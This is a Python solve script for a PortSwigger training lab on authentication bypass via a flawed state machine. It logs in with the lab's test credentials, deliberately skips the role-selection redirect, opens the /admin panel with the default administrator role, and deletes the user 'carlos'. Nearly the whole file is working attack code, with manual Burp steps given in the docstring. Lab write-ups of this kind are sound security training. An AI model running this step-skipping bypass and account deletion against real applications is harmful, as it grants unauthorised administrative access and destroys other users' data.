#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Authentication bypass via flawed state machine.

The login flow has two steps: authenticate, then select a role.
Skipping the role selection step causes the app to default to administrator.

This cannot be fully automated via requests (the "drop" requires Burp Intercept),
but this script demonstrates what the skipped step achieves — accessing /admin
directly after authentication without completing role selection.

Manual steps:
  1. Enable Burp Intercept.
  2. Log in as wiener/peter — forward the POST /login.
  3. Drop the redirect to the role selector.
  4. Disable Intercept and browse to /admin.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def solve(lab, username="wiener", password="peter"):
    s = requests.Session()
    s.verify = False

    # Step 1: Get CSRF token from login page
    r = s.get(f"{lab}/login")
    csrf = re.search(r'name="csrf" value="([^"]+)"', r.text)
    if not csrf:
        print("[-] CSRF token not found.")
        return
    csrf_token = csrf.group(1)

    # Step 2: Submit credentials — do NOT follow any role-selection redirect
    r = s.post(
        f"{lab}/login",
        data={"csrf": csrf_token, "username": username, "password": password},
        allow_redirects=False,  # Stop after credentials — skip role selection
    )
    print(f"[*] Login status: {r.status_code}  Location: {r.headers.get('Location')}")

    # Step 3: Go directly to /admin (role defaults to administrator)
    r = s.get(f"{lab}/admin")
    if "Admin panel" in r.text or "carlos" in r.text:
        print("[+] Admin panel accessible — role defaulted to administrator!")
    else:
        print(f"[-] Admin panel not accessible. Status: {r.status_code}")
        return

    # Step 4: Delete carlos
    csrf2 = re.search(r'name="csrf" value="([^"]+)"', r.text)
    if csrf2:
        s.get(f"{lab}/admin/delete", params={"username": "carlos", "csrf": csrf2.group(1)})
        print("[+] Carlos deleted — lab solved!")


def main():
    parser = argparse.ArgumentParser(
        description="Solve Authentication Bypass via Flawed State Machine lab"
    )
    parser.add_argument("lab_url", help="Lab base URL")
    args = parser.parse_args()

    solve(args.lab_url.rstrip("/"))


if __name__ == "__main__":
    main()
